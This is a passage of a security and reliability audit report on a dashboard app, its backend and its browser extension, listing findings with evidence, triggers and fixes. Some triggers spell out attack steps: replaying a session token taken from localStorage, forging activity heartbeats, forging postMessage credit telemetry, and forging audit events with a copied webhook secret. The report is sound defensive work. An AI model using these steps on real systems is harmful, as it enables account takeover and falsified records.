**Also at:** `backend/auth.py:71`, `backend/auth.py:158`, `backend/auth.py:170`, `backend/auth.py:355`, `backend/routers/auth_router.py:196`

**Evidence**
```python
if not cooldown_elapsed:
    if _redis_required():
        raise RuntimeError("Redis authentication state is disabled after a connection failure.")
# _redis_required() defaults to True when ENVIRONMENT=production
```
**Trigger:** Any Redis timeout (socket_timeout=2) marks the client disabled; for the next 30 s every _decode_session_token -> _redis_get raises RuntimeError (500, or 401 + logout through CHK-01); concurrent callers that lose the non-blocking reconnect lock also raise.

**Impact:** Saturates: availability is capped by Redis. Breaks at: the first Redis restart or failover. Because: sessions are signed tokens that verify without Redis, and Redis only holds revocations, yet its absence is fatal instead of falling back to the DB-backed user.session_revoked_at check that already exists. Each request also makes 2 sync Redis round trips.

**Fix:** During the cooldown, skip only the Redis revocation lookup and rely on user.session_revoked_at (already checked in resolve_session_user), and alert; stay fail-closed only for the login rate limiter. Use one Redis client (auth.py's sync client and utils/cache's async client duplicate config).

**Verify:** Integration test: stop Redis, GET /api/auth/me with a valid token -> 200; a token issued before session_revoked_at -> 401.

**Adversarial check:** confirmed — auth.py:158-160 and 171-173 raise RuntimeError for the 30 s cooldown when _redis_required() is true (the production default). _redis_get catches only client.get errors, not the raise from _get_redis_client. Applies only when REDIS_URL is set.

---

#### ARCH-004 · users.avatar (base64, up to ~400 KB) is a regular column; 123 db.query(User) sites load it and only 12 defer it
**Severity:** medium · **Confidence:** likely · **Category:** performance · **CWE:** CWE-400  
**Where:** `backend/models_new.py:90` — Data Layer & Migrations (backend) · **Exposure:** authenticated · **Effort:** S
**Also at:** `backend/models_new.py:90`, `backend/routers/activity_router.py:542`, `backend/routers/activity_router.py:503`, `backend/routers/it_tools_router.py:2978`, `backend/utils/credit_report/live_sheet.py:267`, `backend/utils/avatar_urls.py:120`, `backend/auth.py:424`

**Evidence**
```python
avatar = Column(Text)  # Base64 encoded or URL
users = db.query(User).filter(User.is_active == True).all()   # /api/activity/all-users
# auth.py:422: 'leave out the avatar, a base64 image of up to a few MB'
```
**Trigger:** Any list over users (all-users and department activity, task assignee/approver lookups, the single-seat holder lookup on the 6 s Tools poll) loads full User rows.

**Impact:** Saturates: DB network/IO and worker memory. Breaks at: ~1k users with legacy photos (1k x 400 KB = ~400 MB read for one /api/activity/all-users call). Because: avatar is not deferred at mapper level, so every ORM User load pulls it; the per-request auth path had to opt out by hand, which shows the cost.

**Fix:** Declare avatar = deferred(Column(Text)) (or Column(Text, deferred=True)) on User so it loads only when accessed; better, store photos in R2 keyed by the blake2b hash avatar_urls already computes and keep only the key. Backfill legacy avatars through shrink_avatar().

**Verify:** SQLALCHEMY_ECHO=1 on GET /api/activity/all-users: the SELECT must not list users.avatar. Measure SELECT sum(length(avatar)) FROM users before/after the backfill.

**Adversarial check:** confirmed — models_new.py:90 avatar is a plain Column(Text), not deferred, and activity_router.py:542 loads full User rows for every active user. Only resolve_session_user defers it (auth.py:424).

---

#### SEC-008 · Session token copied into localStorage/sessionStorage and sent as X-Session-Id, nullifying the HttpOnly cookie _(verifier changed severity from high)_
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-922  
**Where:** `my-dashboard/src/services/api.js:41` — Frontend Auth & API Client (frontend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `my-dashboard/src/services/api.js:23-30`, `my-dashboard/src/services/api.js:396-405`, `my-dashboard/src/services/api.js:1393-1396`, `my-dashboard/src/services/api.js:457-459`, `backend/routers/auth_router.py:961`, `backend/auth.py:441`, `browser-extension/tool-hub-autologin-updater-test/content-dashboard.js:237-241`, `backend/auth.py:302`, `backend/auth.py:443`, `my-dashboard/src/services/api.js:26`, `backend/routers/it_tools_router.py:2880`

**Evidence**
```js
const targetStorage = rememberMe ? window.localStorage : window.sessionStorage;
targetStorage.setItem(SESSION_TOKEN_STORAGE_KEY, normalized);
...
config.headers['X-Session-Id'] = sessionToken;
// backend login returns "sessionToken": session_id (same value as the HttpOnly cookie, 30-day max_age)
```
**Trigger:** Any script on the dashboard origin (XSS via SEC-F02, a compromised npm dependency, or any browser extension with dashboard host access) runs localStorage.getItem('rmw_session_token_v1') and replays it from anywhere as header X-Session-Id. The session fingerprint is only the User-Agent, which the attacker copies.

**Impact:** Breaks the rule that the session secret is never readable by JavaScript: the backend sets httponly=True on session_id but hands the same value to JS in the login body and accepts it as a header. One XSS becomes a 30-day account takeover (admins included), not just in-page actions.

**Fix:** Stop returning sessionToken in the login body for browser clients, and drop storeSessionToken and X-Session-Id from api.js; rely on the HttpOnly cookie (withCredentials is already true). The extension reads this key today (content-dashboard.js:237), so give it a dedicated hand-off: POST /api/auth/extension-token issues a separate, scoped, short-lived token, delivered over an origin-checked window.postMessage and revocable on its own. Authenticate the WebSocket with the cookie or a one-time WS ticket instead of rmw-token.<session>.

Correction from verification: Simpler non-breaking path: keep X-Session-Id support server-side for the extension (it reads the cookie through chrome.cookies.get), stop returning sessionToken in the login body, and stop storing it in the SPA. The SPA WebSocket currently authenticates with the rmw-token subprotocol. If you drop the JS token, the WS must move to a one-time WS ticket at the same time as SEC-013 removes the cookie fallback, or the WS breaks.

**Verify:** After the change: log in, run Object.keys(localStorage).concat(Object.keys(sessionStorage)) in DevTools -> no rmw_session_token_v1; the POST /api/auth/login response has no sessionToken; curl with -H 'X-Session-Id: <cookie value>' and no cookie returns 401 on browser routes.

**Adversarial check:** downgraded — Accurate, but on its own this is defence in depth. It amplifies an XSS (SEC-015) or a malicious extension but needs one to be exploitable. The extension does not need localStorage at all: it already reads the HttpOnly cookie via chrome.cookies (background-main.js:448-470). So removing sessionToken from JS is cheaper than the proposed new token hand-off.

**Merged duplicates:** SEC-019 (security-A): 30-day bearer session token stored in localStorage; device fingerprint is only a User-Agent hash

---

#### SEC-033 · Activity clock trusts client-reported active/idle seconds: an employee can post a full day of active time
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-602  
**Where:** `backend/routers/activity_router.py:125` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/routers/activity_router.py:22`, `backend/routers/activity_router.py:133`

**Evidence**
```python
incoming = [_clamp_seconds(active), _clamp_seconds(idle), _clamp_seconds(away)]   # clamps only to DAY_SECONDS
...
row.active_time = min(DAY_SECONDS, sum(value[0] for value in devices.values()))
```
**Trigger:** At 09:00 POST /api/activity/heartbeat {"status":"active","active_seconds":86400,"device_id":"<valid id>"}: today active_time becomes 24 h. Several device_ids are summed as well.

**Impact:** Breaks the invariant: active time <= wall-clock time since login. Productivity figures shown to HOD/faculty/admin (department, all-users, live-stats) are forgeable by any employee.

**Fix:** Server-side cap: per device accept increments of at most (now - previous[3]) + small slack, and cap the row total at (now - login_time); reject counter_day other than today.

**Verify:** Test: heartbeat with active_seconds=86400 one minute after start-session leaves active_time <= ~80 s.

**Adversarial check:** confirmed — activity_router.py:125-133 clamps only to DAY_SECONDS and keeps max(previous, incoming), so a single heartbeat claiming 86400 s sticks.

---

#### ARCH-006 · Per-process in-memory state breaks with 2 workers / 2 hosts: OTP single-use tickets, presence sockets, avatar cache, rate limits, realtime bus
**Severity:** medium · **Confidence:** confirmed · **Category:** architecture · **CWE:** CWE-362  
**Where:** `backend/routers/it_tools_router.py:1692` — IT Tools Vault & Extension Sessions (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/routers/it_tools_router.py:1692`, `backend/routers/it_tools_router.py:1695`, `backend/routers/it_tools_router.py:3298`, `backend/routers/it_tools_router.py:3411`, `backend/utils/avatar_urls.py:29`, `backend/utils/avatar_urls.py:104`, `backend/routers/assistant_router.py:100`, `backend/routers/auth_router.py:84`, `backend/routers/auth_router.py:118`, `backend/auth.py:25`, `backend/auth.py:457`, `backend/utils/notification_bus.py:119` (+1 more in findings.json)

**Evidence**
```python
_otp_consumed_tickets: dict[str, float] = {}
_single_seat_presence_sockets: dict[tuple[int, int], set] = {}
expiring = close_code != WEBSOCKET_CLOSE_SERVICE_RESTART and key not in _single_seat_presence_sockets
MAX_CACHED = 300; DB_RESCAN_SECONDS = 60   # avatar_urls.py
```
**Trigger:** 2 workers (current production) or a 2nd instance: (a) an OTP fetch for a launch ticket on worker A, a replay on worker B passes the already-fetched check; (b) a user with presence sockets on both workers closes one tab, the worker that saw the close finds no local socket and expires the seat lock while it is still in use; (c) an avatar link minted by A is requested from B, B rescans once, then returns 404 for 60 s, and with >300 photo users the LRU evicts keys during the scan; (d) assistant/login rate limits become N x the configured limit; (e) without Redis, logout only revokes on the worker that handled it; (f) notification_bus is UDP on 127.0.0.1, so a second host never receives realtime events.

**Impact:** Invariants 'OTP fetched once per launch', 'seat lock held while any tab is open', 'avatar links resolve', 'N requests per window' hold per worker, not system-wide. Scaling beyond one host silently drops realtime delivery.

**Fix:** Move single-use tickets to Redis SET key 1 NX EX ttl (or a DB unique table), presence to a Redis set or DB heartbeat column, the assistant rate limit to the existing Redis INCR helper (_check_simple_rate_limit), avatars to R2 objects keyed by hash (or a stored avatar_hash column), and the notification bus to Redis pub/sub when REDIS_URL is set. Fail startup when WEB_CONCURRENCY>1 and Redis is missing.

**Verify:** Run 2 workers behind a round-robin proxy; script: fetch OTP twice with one ticket (expect 409 on the 2nd), open/close presence sockets across workers, request avatar URLs 50 times (expect zero 404s).

**Adversarial check:** confirmed — The dicts at it_tools_router.py:1692-1695, the rate limit at assistant_router.py:99-116 and the rest live in each process, and production runs 2 workers.

---

#### BUG-015 · Reports module buckets by UTC days (naive start_dt, func.date(created_at), date.today()) while the Credit Report uses IST, so the same period gives different totals
**Severity:** medium · **Confidence:** confirmed · **Category:** bug · **CWE:** CWE-682  
**Where:** `backend/routers/reports_router.py:68` — Reports & Credit Reports (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/routers/reports_router.py:111-118`, `backend/routers/reports_router.py:534-539`, `backend/routers/reports_router.py:640-645`, `backend/routers/reports_router.py:894-899`, `backend/routers/reports_router.py:1632-1634`, `backend/utils/usage_intelligence/service.py:114`, `backend/utils/credit_report/facts.py:630 (correct IST shift)`

**Evidence**
```python
end_date = _parse_date(end) or date.today()
start_dt = datetime(start_date.year, start_date.month, start_date.day)
GenerationRecord.created_at >= start_dt,   # created_at is naive UTC
func.date(GenerationRecord.created_at).label('day')
```
**Trigger:** A generation at 02:00 IST on 1 Dec (20:30Z on 30 Nov): the December Reports overview excludes it and the daily chart puts it on 30 Nov, while the Credit Report includes it in December. Before 05:30 IST, default 'today' periods resolve to yesterday.

**Impact:** Two reports disagree on monthly counts and credits. Daily trends shift after-midnight work by a day, and month-end totals leak into the neighbouring month.

**Fix:** Return UTC bounds from _resolve_period (start_dt - LOCAL_TZ_OFFSET) the way usage_intelligence.resolve_period does. Bucket with created_at + interval '330 minutes'. Compute today as (utcnow()+IST).date().

**Verify:** Insert a record at 2026-11-30T20:30Z; the report for 2026-12-01 counts it under 2026-12-01.

**Adversarial check:** confirmed — reports_router.py:70-76 builds naive day bounds from date.today() and compares them to naive-UTC created_at.

---

#### LEAK-003 · Runtime data committed to git: SQLite DBs with user hashes and encrypted credential/TOTP rows, uploads, and uvicorn logs containing session tokens and staff emails
**Severity:** medium · **Confidence:** confirmed · **Category:** leak-secret · **CWE:** CWE-532  
**Where:** `backend/uvicorn-local-8001.out.log:1` — Deploy & Config (infra) · **Exposure:** internal · **Effort:** S
**Also at:** `backend/task_db.sqlite`, `backend/phase4_totp_verify_runtime.db`, `backend/archive_db.sqlite`, `task_db.sqlite`, `backend/uploads/`, `backend/uvicorn-local.err.log`, `backend/uvicorn-local.out.log`

**Evidence**
```
WebSocket /api/tasks/ws/notifications?session_token=eyJ1****  [accepted]   (44 token occurrences across tracked logs)
Operational DB: postgresql://post****:****@aws-1-ap-south-1.pooler.supabase.com:6543/postgres
users: 8 rows with $2b$ bcrypt hashes (several @gmail.com); phase4 db: it_portal_tool_credentials + TOTP row
```
**Trigger:** Anyone with repo read access (or a leaked clone) runs git show HEAD:backend/uvicorn-local-8001.out.log or opens task_db.sqlite.

**Impact:** Breaks the invariant: no credentials or PII in source control. Session tokens are stateless itsdangerous tokens (30-day max age): probably expired, but valid if signed with a still-current SECRET_KEY within 30 days. Logs expose staff emails and the production DB host (password was masked in the log); DBs expose bcrypt hashes and encrypted vault rows crackable offline if the Fernet key ever leaks.

**Fix:** git rm --cached the *.sqlite, *.db, uploads/* and uvicorn-*.log files, add to .gitignore, consider history purge (git filter-repo); rotate SECRET_KEY if logs came from a machine using the prod key (logs everyone out); stop accepting ?session_token= on the WebSocket (SEC-C10).

Correction from verification: Correction: the logged Operational DB URL already prints **** for the password (_mask_db_url), so no DB password leaks through that line. The session tokens and DB rows are still exposed.

**Verify:** git ls-files | grep -E "\.(sqlite|db|log)$|uploads/" returns nothing.

**Adversarial check:** confirmed — git ls-files lists backend/*.sqlite, phase4_totp_verify_runtime.db and 10 uvicorn-*.log files.

---

#### PERF-003 · mark-delivered/mark-read load every message id in the conversation's whole history on every call
**Severity:** medium · **Confidence:** confirmed · **Category:** performance · **CWE:** CWE-1050  
**Where:** `backend/routers/groups_router.py:987` — Messaging & Notifications (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/routers/groups_router.py:1028-1036`, `backend/routers/direct_messages_router.py:688-696`, `backend/routers/direct_messages_router.py:732-740`, `backend/routers/direct_messages_router.py:456-512 conversation list ranks the user's full DM history on every poll`

**Evidence**
```python
rows = (db.query(GroupChatMessage.id, GroupChatMessage.sender_id)
    .filter(GroupChatMessage.group_id == group.id,
            GroupChatMessage.sender_id != current_user.id,
            GroupChatMessage.deleted_at.is_(None))
    .all())
```
**Trigger:** Opening a group with 50k historical messages, or each incoming message while it is open: fetches 50k ids, then a receipts query with a 50k-element IN list, per member, per event.

**Impact:** O(history) work on a per-message hot path that grows without bound with chat age and member count.

**Fix:** Only select messages lacking a receipt (anti-join where r.id IS NULL OR r.seen_at IS NULL), or keep a per-member last_read_message_id watermark and insert receipts with INSERT ... SELECT ... ON CONFLICT DO NOTHING.

**Verify:** EXPLAIN ANALYZE mark-read on a seeded 50k-message group before and after; rows touched should be bounded by unread messages.

**Adversarial check:** confirmed — groups_router.py:987-996 and 1029-1037 load every message id in the group on every call and send them all as an IN list to _mark_group_receipts.

---

#### SEC-059 · Sheet Activity webhook secret lives in a container-bound Apps Script, so every spreadsheet editor can read it and forge audit history for any spreadsheet
**Severity:** medium · **Confidence:** likely · **Category:** security · **CWE:** CWE-522  
**Where:** `apps-script/Code.gs:228` — Sheets & Sheet Activity (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `apps-script/Code.gs:1-14 (bound script, secret in Script Properties)`, `apps-script/Code.gs:236-240`, `apps-script/RankingLog.gs:93-103 (same secret)`, `backend/routers/sheet_activity_router.py:44-53 (one global secret)`, `backend/routers/sheet_activity_router.py:84-89 (optional spreadsheet allowlist; not set in render.yaml)`, `backend/routers/sheets_router.py:615-622 (ranking-results uses the same secret)`, `backend/services/sheet_activity_service.py:50,121 (userEmail taken from the payload)`

**Evidence**
```js
var props = PropertiesService.getScriptProperties();
return { url: props.getProperty('BACKEND_URL'), secret: props.getProperty('WEBHOOK_SECRET') };
...
headers: { 'X-Sheet-Activity-Secret': s.secret },
```
**Trigger:** An editor of any tracked spreadsheet opens Extensions > Apps Script > Project settings (container editors can edit the bound script) and copies WEBHOOK_SECRET. They then POST /api/sheet-activity with events for any spreadsheetId, carrying any userEmail, old/new values and timestamps. They can also POST /api/sheets/ranking-results.

**Impact:** Breaks the invariant that Sheet Activity is a trustworthy audit trail: edits can be fabricated and attributed to colleagues on this sheet, or on any sheet if the optional allowlist is unset. One leaked secret covers every sheet and the ranking ingest.

**Fix:** Use a per-spreadsheet key: HMAC(SHEET_ACTIVITY_WEBHOOK_SECRET, spreadsheetId) computed on the server. Each script holds only its own key, and the backend rejects events whose spreadsheetId does not match the key used. Make the allowlist (or TrackedSheet registration) mandatory in production. Prefer a standalone script project owned by an admin, so editors cannot read its properties. Mark userEmail in the UI as reported by the client.

**Verify:** As a non-owner editor, confirm the secret is visible in Script Properties. After the fix, an event for sheet B signed with the sheet A key returns 401.

---

#### BUG-001 · Kling usage-event dedupe is check-then-insert with no unique key: concurrent/retried POSTs create duplicate usage events (root cause of merge_duplicate_kling_usage_events.py) _(verifier changed severity from high)_
**Severity:** medium · **Confidence:** likely · **Category:** bug · **CWE:** CWE-362  
**Where:** `backend/routers/it_tools_router.py:3937` — IT Tools Vault & Extension Sessions (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/routers/it_tools_router.py:3956-3970`, `backend/routers/it_tools_router.py:3974-3987`, `backend/routers/it_tools_router.py:4242-4276`, `backend/db_migrations.py:704-707 (non-unique indexes only)`

**Evidence**
```python
usage_event = db.query(ITPortalToolUsageEvent).filter(tool_id==tool.id, credential_id==credential.id, or_(*stable_dedupe_filters)).first()
...
usage_event = ITPortalToolUsageEvent(tool_id=tool.id, ..., generation_id=generation_id, ...)
db.add(usage_event)  # no unique index, no lock, no IntegrityError fallback
```
**Trigger:** Two POST /api/it-tools/extension/usage-event for the same Kling job arrive within milliseconds: the clicker's xhr_response and a teammate's asset_history_discovered on the same account, or an extension retry after a slow response. Both SELECTs miss under READ COMMITTED, and both INSERT.

**Impact:** Invariant 'one usage event per Kling job per account' is not enforced by the DB. Each duplicate carries the full credits_burned. The it-tools usage report, Kling exports and Usage Intelligence sum usage events with no dedupe, so credits are double-counted, often under two people. Only the Credit Report masks it (find_recorded_twice, exact generation_id only).

**Fix:** After running the merge script, CREATE UNIQUE INDEX CONCURRENTLY ON it_portal_tool_usage_events(tool_id, credential_id, generation_id) WHERE generation_id IS NOT NULL. Wrap the insert in a savepoint; on IntegrityError re-select and take the update branch (the pattern sync_generation_record_from_usage_event uses). For clicks with no id, take pg_advisory_xact_lock(tool, credential, user) before the 8-second window lookup.

Correction from verification: A partial unique index on (tool_id, credential_id, generation_id) WHERE generation_id IS NOT NULL will fail to build until existing duplicates are merged. Run merge_duplicate_kling_usage_events.py first and build with CREATE UNIQUE INDEX CONCURRENTLY outside a transaction.

**Verify:** Fire 2 concurrent requests with the same generation_id against Postgres and assert COUNT(*)=1. Run the GROUP BY tool_id, credential_id, generation_id HAVING count(*)>1 query before and after.

**Adversarial check:** downgraded — The check-then-insert with no unique key is confirmed (it_tools_router.py:3937-3990; db_migrations.py:704-707 has non-unique indexes only). The impact is double-counted credits in reports (no money moves), and the code comments show the observed duplicates came mostly from id-mismatch, not this race. Medium.

---

#### BUG-004 · Lost updates on Task.metadata_json: concurrent approvals and worker submissions overwrite each other (no row lock) _(verifier changed severity from high)_
**Severity:** medium · **Confidence:** likely · **Category:** bug · **CWE:** CWE-362  
**Where:** `backend/routers/tasks_router.py:2016` — Tasks API (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/routers/tasks_router.py:6388-6391 approve_task vote path`, `backend/routers/tasks_router.py:2151-2189 _record_task_worker_submission`, `backend/routers/tasks_router.py:6135-6148 submit_task ALL mode`, `backend/routers/tasks_router.py:4590-4598 stage all-mode approval`, `backend/routers/tasks_router.py:7135 hold_task`, `backend/routers/tasks_router.py:6686 only with_for_update in the file`

**Evidence**
```python
def _record_task_approval_vote(task, user_id):
    meta = dict(task.metadata_json or {})
    votes = _task_approval_votes(task)
    votes.add(int(user_id))
    meta[TASK_APPROVAL_VOTES_META_KEY] = sorted(votes)
    task.metadata_json = meta
```
**Trigger:** approval_mode 'all' with approvers A and B; both click Approve within ~100ms. Each reads votes={creator}, adds itself, writes the whole JSON; last commit wins, one vote lost, both told 'awaiting other approvers'. Same for two assignees submitting in submission_mode 'all' (one submission vanishes, task waits forever), stage all-mode approvals (each sees the other's approved_at as NULL, stage stays SUBMITTED), and hold vs approve.

**Impact:** Invariant 'every recorded vote/submission persists' violated; tasks stick in submitted/worker_submission_pending while history says the vote was recorded.

**Fix:** Load the task with .with_for_update() in every mutating handler (one _load_task_for_update helper), or add version_id_col on Task (task_version exists) and retry on StaleDataError. Longer term: votes/submissions as rows with unique (task_id,user_id).

Correction from verification: SELECT ... FOR UPDATE inside these async handlers would hold a row lock while the event loop is blocked (BUG-003). Fix BUG-003 first, or use version_id_col on task_version with retry.

**Verify:** Two threads approve as different required approvers with a barrier before commit; assert COMPLETED and both ids in votes. Fails today.

**Adversarial check:** downgraded — Read-modify-write of metadata_json with no lock is confirmed (tasks_router.py:2016-2022; the only with_for_update is at :6686). Triggering it needs two approvers or assignees acting within the same handler window, and the lost vote can be recovered by re-approving. That is a harder-to-trigger workflow bug: medium.

---

#### BUG-007 · Kling history-scan usage events are owned by whoever's browser listed the job, so usage reports credit the viewer
**Severity:** medium · **Confidence:** likely · **Category:** bug · **CWE:** CWE-840  
**Where:** `backend/routers/it_tools_router.py:4245` — IT Tools Vault & Extension Sessions (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/utils/generation_backfill.py:859-864`, `backend/utils/credit_report/dedupe.py:138-140`, `backend/routers/it_tools_router.py:5280-5331`

**Evidence**
```python
usage_event = ITPortalToolUsageEvent(tool_id=tool.id, credential_id=..., user_id=current_user.id,  # also when source == 'asset_history_discovered'
```
**Trigger:** A's extension misses A's Kling submit. B opens Kling on the same shared account, and the history scan posts asset_history_discovered. No starter event exists, so a new event is created with user_id=B.

**Impact:** Ownership invariant split: generation_backfill never makes a history viewer the owner, but the usage event the reports read does. The Kling usage report/export and Usage Intelligence charge A's credits to B. The Credit Report's dedupe only reassigns jobs with 2 or more copies, and drops rows with no client. This is a source of the misattribution the reset_misattributed_* scripts repair.

**Fix:** For history-source creates, store user_id NULL or an owner_status='unknown' flag, keep the viewer in metadata.discoveredByUserId, and apply dedupe.py's sole-starter rule at write time or in every report.

**Verify:** Test: post a history event with no prior click; GET /api/it-tools/usage-report?user_id=<viewer> must not include its credits.

**Adversarial check:** confirmed — it_tools_router.py:4242-4245 sets user_id=current_user.id on every newly created event, including asset_history_discovered.

---

#### PERF-011 · Sheets poller loads the whole exported workbook (up to 50 MB compressed) with openpyxl in full mode inside the web workers
**Severity:** medium · **Confidence:** likely · **Category:** performance · **CWE:** CWE-400  
**Where:** `backend/services/sheets/public_export.py:127` — Sheets & Sheet Activity (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/services/sheets/public_export.py:26 (MAX_BYTES 50 MB)`, `backend/services/sheets/public_export.py:73 (size checked only after the full body is in memory)`, `backend/main.py:339-349 (poll every 90 s in the web workers)`, `backend/routers/sheets_router.py:226 (first poll runs inline)`

**Evidence**
```python
MAX_BYTES = 50_000_000
if len(resp.content) > MAX_BYTES: raise SheetAccessError(...)
wb = load_workbook(io.BytesIO(data), data_only=True)   # not read_only
```
**Trigger:** A tracked sheet grows large, or a sheets_add grantee registers their own link-shared, very dense sheet that exports to about 40 MB of xlsx. Every poll (every 90 s, and inline in POST /api/sheets) builds the full openpyxl object model, typically 20-50x the XML size.

**Impact:** Breaks the invariant that background-job memory is bounded: multi-GB spikes can get a web worker OOM-killed, taking its live requests with it.

**Fix:** Load with load_workbook(read_only=True, data_only=True) and iterate the rows, with a bounded second pass for hyperlinks and colours. Lower MAX_BYTES, stream the download with a byte cap, cap cells per tab, and move polling to a worker process (ARCH-001).

**Verify:** Compare the RSS or tracemalloc peak when parsing a 20 MB export before and after read_only. Add a unit test that rejects an over-cap export.

---

#### REL-009 · RMW AI chat has no concurrency or spend cap: each request holds a sync threadpool slot for up to 6 LLM rounds, so one user can stall a worker
**Severity:** medium · **Confidence:** likely · **Category:** reliability · **CWE:** CWE-770  
**Where:** `backend/routers/assistant_router.py:229` — AI Assistant (backend) · **Exposure:** authenticated · **Effort:** M
**Also at:** `backend/routers/assistant_router.py:44-49 (6 rounds, 20 turns, 40k-char turns)`, `backend/routers/assistant_router.py:103-116 (counts request starts per worker, not requests in flight)`, `backend/routers/assistant_router.py:132-133 (90 s timeout, 2 retries)`, `backend/routers/assistant_router.py:180-191 (max_tokens 16000 per round)`

**Evidence**
```python
@router.post('/chat')
def assistant_chat(...):   # sync def -> AnyIO threadpool (40 threads shared by all sync routes)
    _check_rate_limit(user.id)   # 30 per 10 min, in memory, per worker
    answer = _ask_claude(client, messages, user, model)
```
**Trigger:** A user with the RMW AI grant fires 30 parallel POST /api/assistant/chat requests that need tool lookups (or carry long forged history). Each holds a thread for tens of seconds to minutes, so 30 of 40 threads are busy and every other sync endpoint in that worker queues. The limiter resets per worker and on restart, and there is no daily budget.

**Impact:** Breaks the invariant that one user cannot degrade the API for everyone, and LLM spend is unbounded (Opus-class model, up to about 96k output tokens per request).

**Fix:** Add a per-user in-flight cap (a Redis SET NX lock, 1-2 concurrent) and a global semaphore well below the threadpool size. Use AsyncAnthropic in an async def endpoint so the call does not hold a thread. Move the rate limit to the Redis INCR helper, and add a daily per-user token budget from response.usage.

**Verify:** Load test 30 concurrent chats from one user while timing GET /api/auth/me. p95 should stay flat, and requests over the cap should get 429.

---

#### SEC-022 · Usage, credit-ledger and balance telemetry is accepted from page-forgeable window.postMessage and uploaded with the user's session
**Severity:** medium · **Confidence:** confirmed · **Category:** security · **CWE:** CWE-345  
**Where:** `browser-extension/tool-hub-autologin-updater-test/content-kling.js:3940` — Extension Capture Scripts (frontend) · **Exposure:** authenticated · **Effort:** L
**Also at:** `browser-extension/tool-hub-autologin-updater-test/content-kling.js:3834-3856`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:3059-3086 (syncKlingLedger)`, `browser-extension/tool-hub-autologin-updater-test/background-main.js:3090-3117 (syncKlingBalance)`, `browser-extension/tool-hub-autologin-updater-test/content-freepik.js:2761,2822`, `browser-extension/tool-hub-autologin-updater-test/content-heygen.js:2382,2412,2507,2542`, `browser-extension/tool-hub-autologin-updater-test/content-higgsfield.js:1770-2230`, `browser-extension/tool-hub-autologin-updater-test/content-elevenlabs-capture.js:804`, `browser-extension/tool-hub-autologin-updater-test/content-suno-capture.js:897`, `browser-extension/tool-hub-autologin-updater-test/content-epidemicsound-capture.js:399`

**Evidence**
```js
if (event?.source !== window) return;
if (event?.origin !== location.origin) return;
if (event?.data?.source !== 'rmw-kling-network-telemetry') return;
...
if (event?.data?.type === 'KLING_POINT_BALANCE') { syncKlingBalance(event.data.payload || {}); return; }
if (event?.data?.type === 'KLING_TRADE_HISTORY') { ... syncKlingLedgerRows(rows);
```
**Trigger:** On a launched kling.ai tab the user (or the tool page's own JS / any third-party script on it) runs window.postMessage({source:'rmw-kling-network-telemetry',type:'KLING_TRADE_HISTORY',payload:{rows:[/* fabricated */]}}, location.origin). The isolated content script forwards it and the background POSTs it to /api/it-tools/extension/kling/trade-credits with X-Session-Id.

**Impact:** Integrity of per-user usage, credit-burn and balance reporting (client attribution / credit accounting) cannot be trusted: an employee can fabricate or suppress generation/credit records. The source/origin checks only prove the message came from the same page, which is controllable by design (MAIN world).

**Fix:** Treat all MAIN-world data as untrusted claims: server-side clamp and reconcile (balances monotonic per credential unless a purchase exists, ledger rows de-duplicated by provider ids, reject rows for tasks not created under a usage ticket). Where feasible observe provider responses from the background (chrome.webRequest) rather than page-world hooks. Document the residual trust.

**Verify:** Backend test: ledger rows for unknown task ids / unexplained balance increases are rejected or flagged. Manual: forged postMessage in console produces no accepted backend row.

**Adversarial check:** confirmed — The source/origin checks in content-kling.js do not stop any script in the MAIN world from posting the same message, so an employee can forge telemetry about shared company accounts.

---

#### ARCH-007 · Ownership/identity resolution is copy-pasted into ~13 provider pipelines; this is the root cause behind the merge_duplicate_* / reset_misattributed_* repair scripts
**Severity:** medium · **Confidence:** confirmed · **Category:** architecture · **CWE:** CWE-1041  
**Where:** `backend/providers/heygen/normalization.py:151` — Provider Capture APIs (backend) · **Exposure:** authenticated · **Effort:** L
**Also at:** `backend/providers/freepik/normalization.py:123`, `backend/providers/heygen/normalization.py:151`, `backend/providers/elevenlabs/normalization.py:132`, `backend/providers/envato/normalization.py:104`, `backend/providers/flow/normalization.py:101`, `backend/providers/higgsfield/normalization.py:166`, `backend/providers/suno/normalization.py:131`, `backend/providers/freepik/normalization.py:538`, `backend/providers/heygen/normalization.py:649`, `backend/utils/generation_backfill.py:898`, `backend/utils/credit_report/live_sheet.py:990`, `backend/merge_duplicate_freepik_generation_records.py:1` (+3 more in findings.json)

**Evidence**
```python
7 separate def _is_fresh_enough_for_attribution(...) (heygen's already has a different signature and semantics), 7 separate _project_into_generation_record, 10 GenerationRecord( construction sites; provider capture.py files are 80-87% identical (difflib vs freepik); 45 owner_user_id assignments.
```
**Trigger:** Each provider decides on its own (a) which identity key a generation has (Freepik: creation_id vs identifier vs reference minted a 2nd GenerationRecord), (b) who owns it (whoever's extension observed it; HeyGen credit rows without timestamps reassigned month-old videos), (c) dedupe scope (Kling scoped by portal user, not account). A fix lands in one copy only.

**Impact:** Invariant 'one real generation = one GenerationRecord owned by its real creator' is enforced in 13 places, so it keeps breaking per provider. Every incident needs a hand-written repair script, and reports (which read generation_records) double-count or credit the wrong person until it runs.

**Fix:** Extract providers/common/projection.py: resolve_identity(provider, keys) (look up by ANY key, then one INSERT ... ON CONFLICT on a provider_identity_keys(provider, key) table), decide_owner(event, provider_created_at, captured_at, is_reconciliation) with one tested freshness rule, and upsert_generation_record(...). Each provider's normalization then only maps payload to fields. Add a nightly invariant check (duplicate clusters per provider, owner changes on existing rows) that alerts instead of waiting for a user report.

**Verify:** Property test per provider: replay the same capture with identity fields arriving in any order/subset and from two users; assert exactly one GenerationRecord with owner = first fresh ticketed actor. Run the merge_* scripts in dry-run in CI against a fixture; expect 0 clusters.

**Adversarial check:** confirmed — The attribution logic is copied as described, and the repair scripts are the symptom.

---

#### BUG-014 · Normalization that loses a concurrent-insert race is dropped for good: the newer snapshot (completed status, credits) is never re-normalized _(needs verification)_
